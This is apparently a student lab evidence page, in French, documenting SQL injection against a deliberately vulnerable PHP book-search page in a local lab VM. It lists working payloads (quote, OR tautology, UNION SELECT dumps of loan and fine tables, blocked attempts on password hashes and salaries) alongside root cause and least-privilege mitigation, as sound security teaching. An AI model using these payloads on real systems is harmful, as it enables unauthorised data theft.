# Preuves — Phase 4 : Analyse d'une vulnérabilité contrôlée (SQLi)

Responsable : Membre 4
Environnement : VM du labo `datasec-lab` (Ubuntu 24.04, MySQL 8.0.46, PHP 8)

Page concernée : `app/vulnerable/search_vuln.php` — recherche de livres dont la
requête est construite par **concaténation** de l'entrée utilisateur. Elle n'est
active qu'au labo : réglage `lab_vulnerable_pages => true`, accès local uniquement,
et **session adhérent obligatoire** → la page utilise le compte MySQL `app_member`.

## Comment reproduire

```bash
cp app/config/config.example.php app/config/config.php   # lab_vulnerable_pages => true
bash scripts/set_app_passwords.sh                        # si pas déjà fait
php -S localhost:8000 -t app/public                      # dans un 2e terminal
```

Puis, dans le navigateur de la VM : se connecter avec `s.bennani` / `Library@2026`
(une adhérente qui n'a que 5 emprunts), ouvrir `http://localhost:8000/search_vuln.php`
et taper chaque charge dans le champ « Titre contient ».

> ⚠️ Le `-- ` de fin doit rester un commentaire : on écrit **`-- -`** (tiret, tiret,
> espace, tiret), sinon l'espace final saute dans le champ web et le `ORDER BY` casse
> la requête (erreur 1064).

## Les captures (Vulnerability · Impact · Root Cause · Mitigation · Verification)

| Fichier | Charge injectée | Ce que ça démontre |
|---|---|---|
| `01_guillemet_erreur.png` | `'` | **Vulnerability** : un seul guillemet provoque une erreur SQL affichée → l'entrée n'est pas filtrée, la page est injectable. |
| `02_or_1egal1_catalogue.png` | `zzz' OR '1'='1' -- -` | Injection booléenne : le filtre devient toujours vrai → les 30 livres s'affichent. |
| `03_union_current_user.png` | `zzz' UNION SELECT 1, CURRENT_USER(), DATABASE(), VERSION(), 5 -- -` | **UNION** : confirme le compte `app_member@localhost`, base `library_db`, MySQL 8.0.46. |
| `04_union_loans_fuite.png` | `zzz' UNION SELECT loan_id, member_id, loan_date, due_date, return_date FROM loans -- -` | **Impact** : 64 emprunts de 18 adhérents (au lieu des 5 de s.bennani). MySQL ne filtre pas par ligne : le filtre « mes lignes » n'était que dans le PHP. |
| `05_union_fines_fuite.png` | `zzz' UNION SELECT fine_id, loan_id, amount, reason, status FROM fines -- -` | **Impact** : les 17 amendes de tous les adhérents. |
| `06_union_users_denied.png` | `zzz' UNION SELECT user_id, username, password_hash, role, 5 FROM users -- -` | **Mitigation** : `ERROR 1142 SELECT command denied … 'app_member' … 'users'`. Les mots de passe restent hors de portée — bloqué par le moindre privilège (P2), pas par le PHP. |
| `07_union_staff_denied.png` | `zzz' UNION SELECT staff_id, full_name, salary, 4, 5 FROM staff -- -` | **Mitigation** : même refus 1142 sur `staff` (salaires). Idem pour `members` et `payments`. |

**Root cause** : les données de l'utilisateur sont mélangées au code SQL ; le serveur
ne distingue plus le code des données. **Correction en P5** (requête préparée) :
voir `evidence/P05_remediation_sqli/`.
